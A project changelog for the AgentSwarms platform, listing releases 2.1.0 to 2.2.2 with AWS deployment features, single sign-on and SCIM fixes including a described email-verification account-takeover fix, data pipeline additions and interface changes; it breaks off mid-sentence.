# Changelog

Notable changes to AgentSwarms. Newest first.

This file exists partly for you and partly for the person evaluating whether
this project is maintained — an absent changelog reads as abandonment risk
regardless of how active the commit log is.

Dates are the date work landed. From 1.0.0 the project cuts numbered
releases as git tags (see the GitHub Releases page); `main` remains the
development branch and may be ahead of the latest tag.

---

## Unreleased

Nothing yet.

## 2.2.2 — 2026-12-22

AgentSwarms 2.2.2 is for installs on AWS first: Amazon Bedrock is connected from the start, with
the models your region offers in every model list, alarms arrive by e-mail, and one command stops an
install and starts it again. For everyone, agents mask phone numbers the way most of the world
writes them, topics separated by commas work, the first answer from a small knowledge base comes
sooner, and the AI Analyst keeps a question while you open another page. Read Upgrading before you
move: one migration, which the app also runs without, and a setting to check on your agents.

### Upgrading

- One migration, `20270111020000_small_collections_searched_whole.sql`: searches of small knowledge
  bases in Postgres get faster. The app works the same with or without it.
- **Check the kinds of personal data ticked on your agents** (Guardrails, *Detect*). Ticking several
  quickly could save only the last (below). An agent with none ticked looks for the recommended five.

### Added

- **On AWS, Amazon Bedrock is connected from the start.** An install from `deploy/aws/terraform`
  calls it with its own role, so there is no key to create or store, and every model list shows
  what the region offers. Usage is billed to the deployment's AWS account, for everyone who can
  sign in until a model rule limits it. The private endpoint costs about $15 a month in two zones:
  `bedrock_private_endpoint = false` leaves it out, `enable_bedrock = false` leaves out all of it.
  An administrator opens some models once in the Bedrock console (docs/deploy/AWS.md). Hong Kong
  has no Bedrock.
- Bedrock models work everywhere other providers' do, with tools and images: the analyst, Sheets,
  dashboards, notebooks, swarms and the drafts. `BEDROCK_REGION` calls another region.
- **AWS: alarms by e-mail and a dashboard**, for the database, the load balancer, the services and
  the hosts. Confirm the first message AWS sends to the administrator's address, or none arrives.
  At most about $5 a month; `monitoring = false` leaves them out.
- **AWS: `scripts/power.sh` stops an install and starts it again**, on ECS and VMs, keeping its
  data and its address.
- AWS: when a zone has none of one machine type, the hosts take the next one
  (`instance_type_fallbacks`). An existing EKS cluster keeps its one type until its node group is
  replaced.
- A chat turn's log line says how long the platform took before asking the model, and when the
  first words went out.

### Changed

- **The Support Copilot template** answers a question about a policy from the knowledge base, where
  it used to send any question with "return" or "refund" in it to a person. A request a person must
  decide now reaches them with a draft that promises nothing.
- A highly available AWS install starts at about $270 a month in us-east-1, from about $250, with
  the Bedrock endpoint and the alarms.
- The sample knowledge bases are indexed the first time they are searched.

### Fixed

- **Personal data: phone numbers as most of the world writes them were not masked**, such as
  `+91 98765 43210`, `+14155550132` or `415.555.0132`. They are now, as is an e-mail address with
  letters outside English.
- **Of several kinds of personal data ticked quickly on an agent, only the last was kept**, so the
  others were neither masked nor blocked.
- **Allowed and restricted topics separated by commas were read as one topic**, so an agent refused
  the questions it was built for. A topic also matches its words in another order, and in singular
  or plural.
- A message that got no answer says why, in the chat, with *Edit message* and *Send again*. The
  reason used to pass by in a corner, and *Save & resend* did nothing to an unchanged message.
- **A chat turn reaches the model sooner.** The checks before it read the same few records up to
  four times, one after another; they now read each once, side by side.
- **Sheets: one proposal the assistant wrote badly lost all of them**, and showed raw JSON. Each is
  read by itself, and one that cannot be read is named. The suggestions under the box ask a whole
  question.
- **Sheets: Fill with AI could choose a column of formulas and write between them.** It writes only
  into empty cells, and offers a free column.
- Sheets: a shaded row had white gaps where a text ran over an empty cell beside it.
- A search over documents not indexed yet sent 280 characters around one word. It sends a short
  document whole, or a long one's best passages.
- **The first question to a small knowledge base could take several seconds** beside a large one:
  they share one vector index, and it was read far into the large one. Up to 1,000 passages are now
  compared one by one, which also misses none (the migration above).
- **With the Qdrant index down, a question waited up to 16 seconds** before Postgres was searched
  instead. It waits two seconds at most, and half a second once the index is known to be down.
- Indexing a document starts at once. Where the app's clock ran slightly ahead of the database's,
  it waited up to a minute.
- The progress of an index build ends with a count, also when it finished while the tab was away or
  was started by somebody's first question.
- **The AI Analyst keeps a question while you open another page.** Coming back showed nothing of
  it. A question cut off by a reload is offered again, and the tab asks before it closes on one. It
  shows as soon as it is asked, not once the data is loaded.
- The analyst's check of its own work called a table missing that the step had just read, and a
  result of 2,788 rows empty.
- A pipeline run shows the rows each target got, and its log says what the run is waiting for
  before the first line.
- A running swarm step shows how long it has taken and what it is writing. A template's *Save my
  copy* is a button beside its name, where nothing covers it.
- AWS: `terraform destroy` and a first apply no longer fail on the order of permissions, image
  copies work from Git Bash, and the app's server reaches Supabase inside the network on every
  size, not out through the load balancer and back.
- **The AI Analyst failed with "BI call failed (504)" on AWS without a domain.** CloudFront
  gives up on an answer that sends nothing for 60 seconds, and the analyst's calls sent nothing
  until the model had finished, which takes a reasoning model minutes. The model's answer was
  paid for and lost. A call still waiting after 45 seconds now keeps its connection open until
  the answer is there, as a long chat turn already did. The same goes for AI-built dashboards,
  questions on an embedded dashboard, and the pipeline, SQL, skill and knowledge graph drafts,
  behind CloudFront, a load balancer, nginx or an ingress, with nothing to set.
- When an answer from a model does not arrive, the message says so and what to try, instead of a
  bare status number.

## 2.2.1 — 2026-12-21

AgentSwarms 2.2.1 is a security release for installs with single sign-on, and worth taking
soon if people can sign themselves up at your identity provider, as they can by default at
Auth0: an address nobody had proved could open a colleague's account. It also makes sign-in
through Okta, Auth0, Active Directory and LDAP work as documented, each with a guide to every
screen, keeps an account the provider deletes recoverable, and stops Microsoft Entra ID from
emptying a group when it removes one person. Agent Chat now says what failed in plain words.
Read Upgrading before you move: 2 migrations, to apply together. An install without single
sign-on signs up and signs in as before.

Tried on a real Okta org, a real Auth0 tenant, and a simulated Active Directory and an LDAP
server behind authentik; Microsoft's published checks for a SCIM server ran against ours too.

### Security

- **Somebody who signed up at your Auth0 with a colleague's address was signed in to that
  colleague's account.** Auth0 lets people make themselves an account by default, and says
  with every sign-in whether they proved the address. Nothing here read that. An address the
  provider itself calls unverified now opens nothing, and the person is told what to do. Any
  provider that sends `email_verified` is held to it; one that says nothing is trusted, as
  your own directory. 2.2.0 and earlier are affected where Auth0, or another provider people
  can sign themselves up at, is connected and someone unverified there has an address on one
  of your domains. Look for such people at the provider. To end the sessions of an account
  they may have reached, ban it and unban it in Admin → IAM → Users.

### Upgrading

- Migrations `20270111000000_sso_unverified_email.sql` and
  `20270111010000_scim_delete_is_held.sql`. The first is the fix above, for the providers you
  have already added as well.
- `SCIM_RATE_LIMIT_PER_MIN` is 1500 unless you set it (it was 300).
- The AWS deployments and the Helm chart give people ten minutes to sign in at their provider
  instead of two, from the next apply; `scripts/setup-selfhosted.sh` does from its next run.

### Added

- **Okta and Auth0 have their own steps in Admin → IAM → SSO → Add provider**, beside AWS IAM
  Identity Center, with the addresses to copy.
- **Guides with a screenshot of every screen**, under Access control in the documentation:
  Okta, Auth0, and Active Directory and LDAP. The last covers which provider to put in front
  of a directory, and what happens here when someone joins, moves, is disabled or has no email
  address. The same is in `docs/IAM.md`.

### Changed

- **An account the identity provider deletes can be recovered.** A SCIM delete was permanent
  at once, on the ground that a provider keeps its own recycle bin. authentik keeps none, and
  sends a delete for everybody who loses access to the application there: one wrong setting
  erased five test accounts here, with everything in them. Such an account is now held for the
  same window as one an admin deletes, and listed under Users with Recover. If the provider
  sends the person again, they get the same account back.
- The SCIM server allows 25 requests a second, as Microsoft Entra ID asks, and tells a provider
  that sends too many when to come back.

### Fixed

- **Taking one person out of a group in Microsoft Entra ID emptied the whole group here.**
  Entra names who leaves in a way of its own, and it was read as "everyone".
- **Following our Okta instructions, nobody could sign in.** They gave the two addresses and
  not the Name ID format; with Okta's default no email address arrives, and every sign-in was
  refused with "SAML Assertion does not contain an email address". The instructions now say
  so for every provider, and the refusal tells the person what their administrator has to
  change.
- **A second account could be made beside one single sign-on had made**, by an admin adding or
  inviting the person, or by somebody signing up with the address. It is refused, and the admin
  is told why.
- **Signing in at the provider for longer than two minutes failed**, with "SAML RelayState has
  expired" in the address bar: too short for a second factor or a first sign-up. It is ten
  minutes now, and the reason is said in words.
- **A name the provider began to send later was asked for all the same.** A new account has
  always taken its name from the provider; for one made before the first and last name were
  sent, only a whole name was read. Two names sent separately are now used as they are. A whole
  name is read under the claim Active Directory, Auth0 and authentik use, too.
- **Someone deactivated while signed in was told their password had changed**, or that
  somebody had signed out everywhere. The notice now names deactivation too.
- SCIM honours `attributes` and `excludedAttributes`: Entra reads groups without their members.
- **On a first sign-in the keyboard shortcuts list no longer opens behind the welcome box.** Both
  opened at once, and the list, which opens by itself only once, was used up where nobody could
  read it. It now opens after the name is saved; a tab closed before that leaves it for the next
  visit.
- The documentation says what Okta leaves off (Create Users, Update User Attributes and
  Deactivate Users are off after connecting), that Okta sends deactivations as `PUT`, and that
  Okta cannot push the same group it assigns the application with.
- **Agent Chat says what failed in plain words.** A failed turn was toasted as the
  provider's own answer behind its name (`openrouter: openrouter [400]: {"error":…}`,
  `gemini: Gemini error [401]: …`), and the chat history, a document that failed to
  build, its preview, the trace panel and a deck's chart note showed the database's or
  the server's text. A document's research warning quoted the search service's response
  (`401: {"error":"invalid key"}`). Each now says what happened and what to do: a
  provider's refusal by its status, in every form the model adapters and the document
  gateway throw it ("gemini did not accept the saved key. Check it under
  Integrations."), and a search or page read by its service ("Brave Search did not
  accept the API key. Check it in the agent's tool settings in the Agent Builder."). A
  provider's plain sentence is still shown, and the developer inspector still shows the
  whole response. The raw error goes to the browser console or the server log, where a
  database error keeps its code and message and a web service its name and status, not
  their details or response bodies.

## 2.2.0 — 2026-12-21

AgentSwarms 2.2.0 makes signing in through an organisation's own directory work end to end.
SAML single sign-on and SCIM were tested against a real identity provider for the first
time, on an install shaped like the AWS one: 18 of the first 40 checks failed on 2.1.0, and
all pass now. A person has one account however they arrive, Require SSO holds on the server,
someone deactivated is out at once, and AWS IAM Identity Center is a choice of its own, with
its steps in the app and its addresses in every AWS deployment's outputs. An install that
does not use single sign-on signs up and signs in as before. Read Upgrading before you move:
4 migrations, to apply together.

### Upgrading

- Migrations `20270109000000_sso_one_account.sql`,
  `20270109010000_require_sso_and_end_sessions.sql`,
  `20270109020000_scim_user_lookup.sql` and
  `20270110000000_sso_proven_addresses.sql`. Apply them together: the first
  links accounts to single sign-on, the last says which may be. Until then,
  single sign-on and SCIM behave as in 2.1.0 (below).
- Nothing changes for an install without single sign-on: sign-up, sign-in,
  invitations and closed public sign-up work as before, and passwords work
  beside a provider that is not required.
- Accounts people signed up themselves on an install that sends no mail are not
  linked by themselves. Review them under Admin → IAM → SSO before turning
  **Require SSO** on.
- With **Require SSO** on, password sessions of everyone but the root admin end
  at their next refresh once the second is applied, as the switch always said.
- A self-hosted install made by `scripts/setup-selfhosted.sh` gets SAML at its
  next run, with a key it makes once.

### Added

- **AWS IAM Identity Center as the identity provider.** Admin → IAM → SSO → Add
  provider offers it beside any other SAML 2.0 provider, with its console steps,
  the two addresses to paste, the attribute mappings to set and an upload for
  its metadata file. Every AWS target has a `single_sign_on` output with those
  addresses, and `tiny` and any install made by `scripts/setup-selfhosted.sh`
  have SAML on. Identity Center sends no SCIM, so people are made at their first
  sign-in; the docs say how leavers are handled.
- **An identity provider can be edited**: its domains, or new metadata when its
  certificate is renewed.
- **Accounts single sign-on does not open are listed, and linked by an admin.**
  Single sign-on opens an existing account only when its address was proven: by
  its mail, by the admin or SCIM that made it, or by a social provider. One that
  signed itself up where no mail is sent is listed under its provider (_Review_)
  until an admin links it, so nobody can sign up as a colleague and share the
  account that colleague's single sign-on would open.
- **Names from the identity provider**: a person made at their first sign-in
  gets their name, not their email address, from Identity Center, Okta, Entra,
  Google or any provider that sends one.
- **One look on every public page, in light and dark.** The front page, About,
  Architecture, Security, Licensing, Contact and the legal pages share a floating
  bar over a still picture of silk, and follow the theme; the openings were a
  navy band in both, and the bar was lost in it.

### Fixed

- **One person had two accounts.** Someone made by SCIM or added by an admin who
  then signed in through the identity provider got a second, empty account:
  their groups, seat and work stayed on the first, and deactivating them reached
  the first while they carried on in the second. They now sign in to their own
  account. Single sign-on also may no longer sign in as the root admin, nor as an
  address outside the provider's domains.
- **"Require SSO" only hid the password form.** A password still got a token
  from the sign-in service, and `/login?native=1` brought the form back for
  anyone. It is now held on the server, for everyone but the root admin.
- **Deactivating someone left them signed in** for up to an hour: their token
  kept reading data. Deactivation, by SCIM or in Admin → IAM, now ends their
  sessions at once.
- **SCIM stopped finding people past 10,000 accounts**, and made them again; a
  list's total was wrong past that too. Lookups are now one query on the
  accounts table.
- **Strangers could use up the identity provider's SCIM allowance**: calls with
  no working token were counted against it. They have an allowance of their own
  per address.
- The IAM guide said SCIM could filter on `displayName`; it never could, and no
  longer says so.
- The welcome form offered a person's email address as their first name.
- **A refused single sign-on said nothing.** The sign-in service sends it back to
  the site's front page, which ignored the reason, so the person just saw the
  front page (a licence without a free seat, too). It now goes on to the
  sign-in page, which says why in words.

## 2.1.0 — 2026-12-20

AgentSwarms 2.1.0 is the release for running it on AWS. Testers who deployed 2.0.0 on a
real account reported forty findings, in the deploys and in the app, and this release
answers each of them. An AWS deployment can now run without a key of yours for three
things: models through Amazon Bedrock, web search through Bedrock AgentCore, and mail
through Amazon SES, which carries sign-in mail too. The guides price every size in six regions. Pipelines capture
changes from, read and load the databases and warehouses people run, with every way of
merging, and read streams through a schema registry, built in or your own. Query history
shows a query's plan and a faster version of it, and a dashboard can use that version.
Large knowledge bases are indexed whole and answer from the passage that matters. A
deleted account can be recovered, and everything can be exported and moved out. The
front, About, Architecture and Security pages are new. Read Upgrading before you move:
13 migrations to apply in order, and on AWS a sender for your mail.

### Upgrading

**Apply these migrations, in order.** The app starts without them, and each part
below works as it did before until its own is applied.

| Migration | For | Until it is applied |
| --- | --- | --- |
| `20261231010000_query_history_plans.sql` | Query history's plans and retention | A plan or a suggestion is shown but not kept, and history follows the trace rule |
| `20261231020000_query_log_source.sql` | Which dashboard and widget a query ran for | A dashboard's Query performance panel says so |
| `20261231030000_etl_quarantine.sql` | Unreadable stream messages set aside | A run that sets one aside stops, and reads it again next time |
| `20261231040000_schema_registry.sql` | The Schema Registry, its shares and gateway scopes | Its page says the registries could not be loaded |
| `20261231050000_schema_registry_connections.sql` | Connecting a registry you already run | Connecting one is refused |
| `20270101000000_deleted_account_notice.sql` | Saying at sign-in that an account was deleted | It says "Invalid login credentials" |
| `20270102000000_account_recovery.sql` | Recovering a deleted account | Deleting stays immediate and permanent |
| `20270103000000_signup_policy_at_commit.sql` | Adding people while public sign-up is off | Adding, inviting and SCIM fail, and Add user says why |
| `20270104000000_kb_index_jobs.sql` | Indexing a document in the background, with its progress | Documents are indexed inside the request |
| `20270105000000_kb_search_depth.sql` | Search in large knowledge bases, and for whole sentences | Keyword search asks for every word of a question at once |
| `20270106000000_lakehouse_statement_limit.sql` | The limit on one person's running Lakehouse statements | Several sent at the same moment can pass it |
| `20270107000000_kb_search_names.sql` | Finding a setting, clause or part number by its name | Such a name counts as its separate words |
| `20270108000000_tavily_integration.sql` | Tavily under Integrations | Saving a Tavily key is refused |

- **Deleted accounts are now held for 30 days**, then removed for good, on every
  install that has not chosen a window (Admin → IAM → Settings → Data retention →
  Deleted accounts). Set it to 0 first if deleting should stay immediate. The app
  also keeps a SHA-256 of a deleted account's address for that long.
- An install that followed `main` and already applied `20270101000000` to
  `20270103000000` applies the earlier ones with `supabase db push --include-all`.

On AWS:

- **Mail.** Sign-in mail now goes through the app. A deployment with neither `smtp`
  nor a Resend key gets an Amazon SES identity: with no domain, AWS mails
  `admin_email` a link to open. If the account has verified that sender already,
  set `email_identity_exists = true`; for no mail at all, `email_provider =
  "none"`. `terraform output mail` says what is left to do.
- Run `terraform init -upgrade`: the roots use one more provider (`hashicorp/http`).
  The app's secret gains two keys, for single sign-on and for signing that mail.
- The ECS hosts of `dev` and `xsmall` change type. Set `instance_type` to keep hosts
  you chose, unless they are a `t` type.

### Added

- **Mail through Amazon SES, with no password.** `EMAIL_PROVIDER=ses` sends by the
  SES API, signed with the AWS role the app runs as. It is the default on the
  ECS, VM and EKS deployments, which verify the sender, make its DNS records in
  Route 53 and limit the role to that one address (`email_provider`,
  `email_from`). SMTP and Resend stay, and an install that uses one keeps it.
- **Sign-in mail goes out with the app's own.** Confirmations, password resets and
  invitations can be handed to the app by the sign-in service, signed
  (`AUTH_EMAIL_HOOK_SECRET`), so one sender and one setting cover every
  message. On by default on AWS; on Supabase's cloud it is its Send Email hook.
- **What AWS costs, by region.** The guides give every size and target in
  N. Virginia, London, Ireland, Frankfurt, Mumbai and Singapore, worked out
  from AWS's price list by `deploy/aws/scripts/estimate.py`, which anyone can
  run again. The figures typed by hand before it were off, the larger sizes by
  the most: `large` was given at about twice its real base.
- **A new front page and About page,** in the security page's style. The front
  page follows one number through a floor plan of the platform, from the system
  it was booked in to the person it was for, and gives what AWS charges in the
  reader's own region. About shows five separate tools becoming one building.
- **A new architecture page.** `/architecture` draws the highly available design
  and lets the reader break it: lose a machine, lose a zone or ship a release,
  and see what carries the work. It then says what each part is for, and what
  plays it on one server, on AWS and on Kubernetes.
- **One bar on every public page.** About, Security, Architecture, the legal
  pages and the handbook have the front page's links, its More menu and its one
  way in: "Sign in", or "Open dashboard" once you are. It said "Lab".
- **A new security page.** `/security` follows one request through each check
  between it and the data, says what you, your infrastructure provider and
  AgentSwarms each answer for under three kinds of hosting, and has a
  quarterly Well-Architected review as a checklist to copy. The limits are
  still on it, with one more: an ended session can open stored files until its
  token expires.
- **Web search with no key, on AWS.** Agents on the ECS, VM and EKS deployments
  search through Amazon Bedrock AgentCore with the app's own role, where AWS
  offers it in the deployment's region; `web_search_region` names another, or
  turns it off (`AGENTCORE_SEARCH_REGION` on other installs). Tavily joins
  Firecrawl under Integrations → Web search, and either can be put first
  (migration `20270108000000_tavily_integration.sql`).
- **Amazon Bedrock without stored keys.** `enable_bedrock` on the AWS deploys lets
  the app call Bedrock with its own role over a private endpoint
  (`BEDROCK_USE_APP_ROLE` elsewhere); the integration then takes a region alone.
- **Provider keys that outlive the stack.** `external_secrets` gives the app
  settings from Secrets Manager secrets made outside Terraform.

- **A schema registry of the app's own.** Data engineering → Schema Registry
  keeps registries of Avro, Protobuf and JSON Schema schemas and their
  versions. A new version is kept only when it is compatible with the ones
  before it under the schema's mode: backward, forward or full, against the
  version before or every version since a checkpoint, none, or disabled (no
  new versions), each format by its own rules. Refused attempts are kept with
  their reasons; any two versions compare side by side; each version carries
  up to 10 metadata pairs; registries are shared with people and groups to
  read. Each registry has an address that speaks the Confluent schema
  registry protocol, so Kafka serializers, connectors and tools register and
  read through it with a gateway key (new scopes: schemas, schemas_write),
  and a Kafka pipeline node can read a built-in registry with no address,
  secrets or allow-list entry.

- **Change data capture from every database.** A source in change data
  capture mode reads the source's own change log where it has one: MySQL and
  MariaDB's binlog, SQL Server's change tables, Oracle's redo log through
  LogMiner, Snowflake's CHANGES, BigQuery's change history, Databricks' change
  data feed and the Lakehouse's snapshots, beside PostgreSQL's replication
  slot. Every other database and warehouse, and those too, can be read by a
  column that moves forward, with a column that marks rows deleted. The same
  rules hold for each: the position is noted before the first snapshot, a run
  that fails reads the same events again, and a log that no longer reaches back
  to the last run stops the run instead of skipping changes. **Check setup** on
  the source step asks the database what is turned on and gives the statement
  for whatever is missing. An update that changes a row's key now deletes the
  old key in the target, on PostgreSQL too, where the row used to stay twice.
  New per-run package: mysql-replication (Apache-2.0).
  The handbook has a new page, Change data capture: the setup statements for
  each source, which steps changes pass through, moving a database with little
  downtime, and the limitations, for every source and for each one.
- **PostgreSQL change data capture loses fewer things in silence.** A large
  text or JSON value that an update did not touch is kept (the log leaves it
  out, and it was loaded as empty). Partitioned tables are read, their rows
  being logged under the partitions' names. A first run whose load failed
  takes its snapshot again, where the next run used to skip it. Dates, JSON,
  arrays and bytes arrive as the snapshot has them, not as text, and a whole
  number longer than 15 digits keeps them all beside a delete. A run now stops
  when a table has no primary key and does not log whole rows (its updates and
  deletes are not in the log), and when the slot it left is gone, instead of
  making a new one. It warns of a TRUNCATE, and of a slot left by a step the
  pipeline no longer has. A preview shows the table's rows.
- **A change data capture source no longer feeds a target that replaces its
  table.** Replace is the write mode a new target starts with, and the first run
  looked right; the second left the table with that run's changes and nothing
  else. The pipeline is refused at save, and the editor says why. A batch source
  with a cursor column may still replace, with a note of what that leaves.
- **Pipelines keep a MySQL or MariaDB connection's SSL setting**, for batch
  reads, loads and the binlog.
- **Admin → IAM names every share.** A shared database connection, app source,
  AI analyst, lakehouse schema or schema registry was listed as "(deleted)"
  while the share worked. A schema registry can be shared from there too, not
  only from its own page, and starred in the list of registries.

- **Oracle: a direct connection, and pipelines read and load it.** An Oracle
  connection may give a host, port and service name instead of (or beside)
  an ORDS URL; the app reaches it with node-oracledb in thin mode (no Instant
  Client, a new dependency, Apache-2.0 or UPL-1.0), and the SQL editor never
  commits on it. Pipelines read it and load into it through python-oracledb:
  run parameters bound as `:p0`, the incremental cursor as a typed literal,
  array inserts, and every merge strategy in Oracle's own statements in one
  transaction, with names in capitals as Oracle folds them. A connection with
  only an ORDS URL is refused at run start, saying what to add.

- **Pipelines load into ClickHouse, Redshift, Trino and Athena.** A database
  target on any of them creates its schema and table when missing, adds the
  columns a run brings, and takes replace, append and every merge strategy,
  change events included, through the same client and connection a source
  uses. Redshift loads through the Data API and applies each load as one
  transaction; Trino and Athena merge with MERGE on Iceberg tables (an Athena
  target may name the S3 location of a new table); ClickHouse, which has no
  MERGE, rewrites the rows a merge touches. Only Oracle still stages through
  object storage.

- **Pipelines read Snowflake, BigQuery, Databricks, Redshift, ClickHouse,
  Trino and Athena.** A database source on any of them reads a whole table or
  a SQL query in that system's dialect, with an incremental cursor pushed down
  to it, through the system's own client and the connection you already
  added. Run parameters in a source query are now sent as bound parameters on
  every database, never pasted into the SQL. The run checks the system's host
  against the sandbox egress allow-list before it starts, and installs the
  client package for that run. Oracle, and Redshift, ClickHouse, Trino and
  Athena as targets, still stage through object storage.

- **Merge strategies on every target, and change data capture through
  steps.** A Merge target takes a strategy: update and insert, chosen actions
  for matching and new keys, update only when a column is newer, replace the
  rows for each value that arrives, flag deleted rows instead of removing
  them, keep history (type 2), or your own SQL, which on a database may be
  several statements in its own dialect. The lakehouse runs every one; a
  database runs dlt's own three and the rest through a staging table, as
  MERGE where the database has it and as UPDATE, DELETE and INSERT on the
  PostgreSQL and MySQL families. Change events from a CDC source now pass
  through row-wise steps (a filter lets deletes through, a quality gate
  judges live events), and every merge target applies them, the latest per
  key winning: into the lakehouse, a delete used to land as a row. Checked
  end to end against PostgreSQL, MySQL, MariaDB and SQL Server.

- **Friendlier ETL editor: Filter rows by conditions, merges your way, new
  targets on the spot.** Filter rows is built from conditions (a column, an
  operator, a value; all or any), with the typed condition kept for what
  rows cannot say. Column pickers list columns before any preview, worked out
  step by step from what a source picker saw. A Merge target says what
  happens to a matching key (update, delete, leave) and a new one (insert,
  skip), or takes a MERGE statement of the owner's own against `{{target}}`
  and `{{source}}`: on the lakehouse it runs as the owner with the query
  editor's rights; on PostgreSQL 15+, SQL Server, Synapse, Snowflake,
  BigQuery and Databricks it runs in the warehouse from a staging table.
  The lakehouse target creates a new schema from its picker, and every
  target checks a new name as it is typed. An aggregate with no group-by,
  one with no aggregations and a join with no right keys now do what the
  editor said; Fill nulls says what it fills with.

- **Connect the schema registry you already run.** New registry → Connect a
  registry shows a registry the team runs elsewhere (anything speaking the
  Confluent registry protocol) on the same pages: its schemas, their
  versions, what changed between them, comparing and the registry's own
  compatibility check. The app reads it as the owner, by the names of the
  owner's secrets, and only when its host is on the egress allow-list;
  registering versions, adding schemas and changing compatibility from here
  are off until its owner allows them, and deleting stays in the registry.
  It can be shared to read without its secrets, and pipelines pick it like a
  registry kept here: their runs read it through the app, with no secrets and
  no allow-list entry of their own.

- **Kafka sources read a schema registry: Avro, Protobuf and JSON Schema.** A
  Kafka node's payload can be Schema registry: each message names the schema
  it was written with, and the run decodes it with that schema from any
  Confluent-compatible registry (Confluent, Karapace, Apicurio's compatibility
  API), with optional basic-auth secrets. References to other subjects are
  resolved, keys written through the registry are decoded, and every row
  carries `_stream_schema_id`. Protobuf is read from the registry's descriptor,
  or from the `.proto` text where the registry will not give one (Karapace 6.2
  refuses for a schema with references). **Check the registry** in the node's
  editor shows whether the pipeline can reach it, the topic's subject, its
  compatibility level, and each recent version with the fields it changed and
  the registry's verdict; it is held to the run's egress allow-list.

- **Unreadable stream messages are set aside, not lost or loaded as junk.** A
  stream node now chooses what happens to a message it cannot read: set it
  aside in the pipeline's new Quarantine tab and go on (the default for new
  nodes), stop the run, or keep it as text (how nodes saved before behave).
  Set-aside messages are recorded before the load, once per position, sealed
  under the owner's key, kept 30 days, and downloadable as JSON lines to fix
  and send again; the reason names the rule broken, never a value.

- **Data-issue alerts.** A pipeline tells its owner when a stream starts using
  a schema version it has not read before (with the fields that changed), when
  a target set to warn sees its data change shape (until now a log line), and
  when a run sets messages aside. On by default; Data issues on the Alerts card.
- **A deleted account can be recovered.** Deleting an account (by its owner,
  or by an admin in Admin → IAM) keeps it for the window in Admin → IAM →
  Settings → Data retention → Deleted accounts, 30 days by default. Meanwhile
  it is signed out everywhere and cannot sign in; its API keys, embeds,
  published dashboards, Delta Sharing tokens, workflow and ETL trigger tokens,
  Slack and Teams apps and scheduled work stop; and nothing it owns is touched.
  Admin → IAM lists it as Deleted, with when, by whom and until when, and offers
  Recover account (the same email and password work again, with everything in
  it) and Delete permanently now. When the window ends the maintenance pass
  deletes it for good and it leaves the list. The sign-in page and an email
  tell the person until when it can be recovered. SCIM `DELETE` stays
  immediate; SCIM cannot reactivate a deleted account.

### Changed

- **The app image no longer carries build tools.** Ten packages the build uses
  (the CSS and router build plugins, the server bundler, the email preview tool,
  a path plugin and four type-definition packages) were listed as run-time
  dependencies, so the image kept them and the 177 packages they bring. They are
  development dependencies now: the image installs 946 packages instead of 1,123,
  and nothing the server loads changed (the same 108 packages, and the image's
  own check that every one survives the prune). See
  `docs/security/assessments/2026-12-18-dependencies.md`.

- **The backup takes file storage too.** `npm run backup` now copies every file in
  every Storage bucket (the documents chat generated, the copies of uploaded
  datasets, profile pictures) into `storage/`, with `storage-objects.json` listing
  each bucket's settings and each file's size. It goes through the storage service
  with the `SUPABASE_URL` and `SUPABASE_SERVICE_ROLE_KEY` the app already has, so a
  self-hosted stack and a hosted project are copied the same way; large files are
  streamed to disk. Encrypted files are copied as stored. The drill checks every file
  is there at its size, and `npm run restore -- <backup> --storage --yes` creates any
  missing bucket and puts the files back. A file whose name would land outside the
  backup folder is refused and the backup says it is incomplete; `--skip-storage`
  leaves storage out. Before this, file storage had to be copied by hand.

- **Download my data: everything that is yours, readable anywhere.** Settings →
  Account → Your data saves one ZIP of your Agent Chat conversations (as Markdown),
  swarm conversations, AI Analyst threads, the documents your agents made, what they
  remember, your notifications and approvals, and your newest 1,000 swarm runs and
  model calls. It is opened with your own key, so it reads as plain text and JSON
  without AgentSwarms and without the deployment key. What you have connected
  (secrets, connections, model providers, MCP servers and the rest) is listed by name;
  passwords, keys and tokens are never in it. Anything whose key is gone is listed
  with the reason in unreadable.json rather than left out without a word. It is
  streamed as it is gathered, limited to two a minute, and audited as
  `account.export`. The handbook's Moving out page shows what each folder holds.

- **The front page speaks to the business that runs it, mostly in pictures.** It used
  to read like an advertisement, in one large panel after another. Each section now has
  its own ground: the hero on the silk, with a picture of where the data goes (your
  systems feed a data platform on your own infrastructure, and only calls to the AI
  model you choose leave it), every line meeting its box at any width; eight short
  answers on a dark band; six teams, each with a picture of what it gets and the
  templates it starts from; a product tour of real screens on a plain band; what IT and
  security ask, beside a table as one viewer sees it; deployment options led by their
  cost on a second dark band; seats and a licence's year on a tinted band; and a closing
  call to action. The top bar is the public site's: the same pill, heights and type, so
  the name and its subtitle no longer touch the bar's edge. The page keeps the standard
  spacing whatever density a reader picked for the app, and its hero is visible before
  the page's script has loaded. Pictures with made-up figures say Example. The connector
  counts it states are held to the code like the handbook's. The licensing page no
  longer says staff use is free for any number of employees; it says the
  administrator's use is free and a licence key adds the rest.
- **A README for both audiences.** It opens with a picture of the product, six reasons
  a business picks it, and a gallery of current screens taken from the bundled samples:
  a budget-against-actual dashboard, the AI analyst with its SQL and check, a support
  workflow with an approval step, a reconciliation pipeline, a generated Word report, a
  lakehouse query, a forecast and every AI call with its cost. Then what each team uses
  it for, what IT and security will ask, what it costs, an architecture diagram, the
  stack and the open interfaces; the full feature list, the honest scorecard and the
  quickstart follow, the quickstart now leading with a release's published images.
- **Container images: public, and without the replaced copyleft services.** Every image
  can now be pulled without signing in. The 1.7.0 and 1.8.0 images of the egress proxy
  and the document renderer, and the Docker socket proxy image, which still held Squid,
  an HAProxy-based proxy, poppler, CairoSVG and LibreOffice, are withdrawn from the
  registry; use 2.0.0. ACKNOWLEDGEMENTS.md says where the source of each image's
  distribution packages is published.

- **A BI project's card shows its dashboard.** The card drew a sketch: tiles where the
  dashboard's widgets sit, each holding the same five bars, pie wedge or grey lines
  whatever its chart was. It now draws the first page itself: each widget's own card,
  from the rows it was last refreshed with, in the dashboard's theme, at the size it has
  on a desktop screen, scaled to the card. A card is drawn when it comes near the
  screen, one dashboard at a time, and kept until the dashboard changes.
- **The README's banner.** It was a picture with its navy background painted in, a black
  box across the full width of GitHub's white page. It is now the brand image on white,
  shown at a medium width.

- **Preview a generated document before downloading it.** In Agent Chat, clicking a
  document's card opens the file over the chat: a deck slide after slide, a workbook
  sheet by sheet with its tabs to switch, a Word report as a page, a PDF page after page.
  It reads the same file Download saves, in the browser.

- **Query history shows each query's plan, and a faster version of it.** Open a query
  and its Plan tab asks the engine it ran on. The Lakehouse, the server's engine and your
  browser run it once more under EXPLAIN ANALYZE and say what it read: files, rows and
  time. A connected warehouse is asked with EXPLAIN, which plans without running, and
  BigQuery shows the plan it kept for the run with a dry run of what the statement reads.
  The Faster version tab lists tips found in the statement and its plan (every column
